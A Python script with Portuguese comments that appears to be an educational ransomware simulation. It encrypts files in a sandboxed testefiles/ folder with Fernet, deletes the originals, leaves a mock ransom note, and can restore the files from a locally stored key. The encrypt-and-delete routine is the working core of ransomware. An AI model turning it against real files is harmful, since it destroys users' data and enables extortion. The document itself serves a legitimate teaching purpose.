#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Ransomware SIMULADO - projeto educacional
=========================================

Demonstra, de forma contida, como um ransomware funciona: criptografa os
arquivos de teste da pasta `testefiles/` e cria uma mensagem de "resgate".
O mesmo script tambem descriptografa os arquivos.

TRAVAS DE SEGURANCA
- So atua dentro de `testefiles/` (caminho fixo e validado).
- Sem persistencia, propagacao, evasao ou exclusao de backups.
- A chave fica em `key.key`, localmente, apenas para permitir a
  restauracao neste exercicio (em um ataque real ela nao ficaria aqui).

USO
    python ransomware.py              # criptografa (pede confirmacao)
    python ransomware.py --yes        # criptografa sem confirmacao
    python ransomware.py --decrypt    # restaura os arquivos
"""

import argparse
import sys
from pathlib import Path

try:
    from cryptography.fernet import Fernet, InvalidToken
except ImportError:
    sys.exit("Dependencia ausente. Execute: pip install cryptography")

BASE_DIR = Path(__file__).resolve().parent
SANDBOX_DIR = BASE_DIR / "testefiles"
KEY_FILE = BASE_DIR / "key.key"
NOTE_FILE = SANDBOX_DIR / "LEIA_ISSO.txt"

EXTENSOES_ALVO = {".txt", ".csv", ".md", ".json", ".log"}

BANNER = """
============================================================
  RANSOMWARE SIMULADO - USO EXCLUSIVAMENTE EDUCACIONAL
============================================================
  Pasta afetada ...: testefiles/ (somente ela)
  Chave ...........: key.key (local, so para este exercicio)
  Reversao ........: python ransomware.py --decrypt
============================================================
"""

MENSAGEM_RESGATE = """\
=============================================================
   SEUS ARQUIVOS FORAM CRIPTOGRAFADOS (SIMULACAO EDUCACIONAL)
=============================================================

Esta e uma simulacao. Nenhum resgate real e exigido e nenhum
dado saiu da sua maquina.

O que aconteceu:
  Os arquivos da pasta testefiles/ foram cifrados com AES
  (Fernet) e receberam a extensao .enc.

Em um ataque real, esta nota normalmente teria:
  - valor de resgate e carteira de criptomoedas;
  - prazo para pagamento;
  - ameacas de vazamento ou destruicao dos dados.

Como restaurar neste exercicio:
  python ransomware.py --decrypt

Prevencao e defesa: docs/defesa.md
"""


def validar_sandbox() -> None:
    """Garante que a pasta de testes existe e esta dentro do projeto."""
    if not SANDBOX_DIR.is_dir():
        sys.exit(f"[erro] Pasta de testes nao encontrada: {SANDBOX_DIR}")
    sandbox = SANDBOX_DIR.resolve()
    if BASE_DIR.resolve() not in sandbox.parents:
        sys.exit("[erro] A pasta de testes esta fora do projeto. Abortando.")


def listar_alvos() -> list[Path]:
    """Lista os arquivos de teste que serao criptografados."""
    alvos = []
    for caminho in sorted(SANDBOX_DIR.rglob("*")):
        if not caminho.is_file():
            continue
        if caminho == NOTE_FILE:
            continue
        if caminho.suffix.lower() not in EXTENSOES_ALVO:
            continue
        alvos.append(caminho)
    return alvos


def criptografar(confirmar: bool) -> None:
    alvos = listar_alvos()
    if not alvos:
        print("[i] Nenhum arquivo-alvo encontrado (ja esta criptografado?).")
        return

    print(f"[i] {len(alvos)} arquivo(s) serao criptografados:")
    for caminho in alvos:
        print(f"    - {caminho.relative_to(BASE_DIR)}")

    if confirmar:
        resposta = input('\nDigite "SIM" para continuar: ').strip().upper()
        if resposta != "SIM":
            print("[i] Operacao cancelada.")
            return

    if KEY_FILE.exists():
        chave = KEY_FILE.read_bytes()
        print(f"\n[i] Reutilizando a chave existente: {KEY_FILE.name}")
    else:
        chave = Fernet.generate_key()
        KEY_FILE.write_bytes(chave)
        print(f"\n[+] Chave gerada e salva em: {KEY_FILE.name}")

    fernet = Fernet(chave)
    for caminho in alvos:
        destino = caminho.with_name(caminho.name + ".enc")
        destino.write_bytes(fernet.encrypt(caminho.read_bytes()))
        caminho.unlink()
        print(f"    [ok] {caminho.name} -> {destino.name}")

    NOTE_FILE.write_text(MENSAGEM_RESGATE, encoding="utf-8")
    print(f"\n[!] {len(alvos)} arquivo(s) criptografado(s).")
    print(f"[!] Nota de resgate criada em: {NOTE_FILE.relative_to(BASE_DIR)}")
    print("[i] Para restaurar: python ransomware.py --decrypt")


def descriptografar() -> None:
    if not KEY_FILE.exists():
        sys.exit(
            f"[erro] Chave nao encontrada: {KEY_FILE.name}.\n"
            "       Rode a criptografia primeiro para gerar a chave."
        )

    fernet = Fernet(KEY_FILE.read_bytes())
    arquivos = sorted(SANDBOX_DIR.rglob("*.enc"))

    if not arquivos:
        print("[i] Nenhum arquivo .enc encontrado. Nada a fazer.")
        return

    restaurados = 0
    for caminho in arquivos:
        try:
            dados = fernet.decrypt(caminho.read_bytes())
        except InvalidToken:
            print(f"    [erro] Chave invalida para: {caminho.name}")
            continue

        original = caminho.with_name(caminho.name[: -len(".enc")])
        original.write_bytes(dados)
        caminho.unlink()
        restaurados += 1
        print(f"    [ok] {caminho.name} -> {original.name}")

    if NOTE_FILE.exists():
        NOTE_FILE.unlink()
        print("[i] Nota de resgate removida.")

    print(f"\n[+] {restaurados} de {len(arquivos)} arquivo(s) restaurado(s).")
    if restaurados != len(arquivos):
        sys.exit("[!] Alguns arquivos nao puderam ser restaurados. Verifique a chave.")


def main() -> None:
    parser = argparse.ArgumentParser(description="Ransomware simulado (educacional)")
    parser.add_argument(
        "--decrypt",
        action="store_true",
        help="restaura os arquivos criptografados",
    )
    parser.add_argument(
        "--yes",
        action="store_true",
        help="nao pedir confirmacao na criptografia",
    )
    args = parser.parse_args()

    print(BANNER)
    validar_sandbox()

    if args.decrypt:
        print("  MODO: restauracao\n")
        descriptografar()
    else:
        print("  MODO: criptografia\n")
        criptografar(confirmar=not args.yes)


if __name__ == "__main__":
    main()
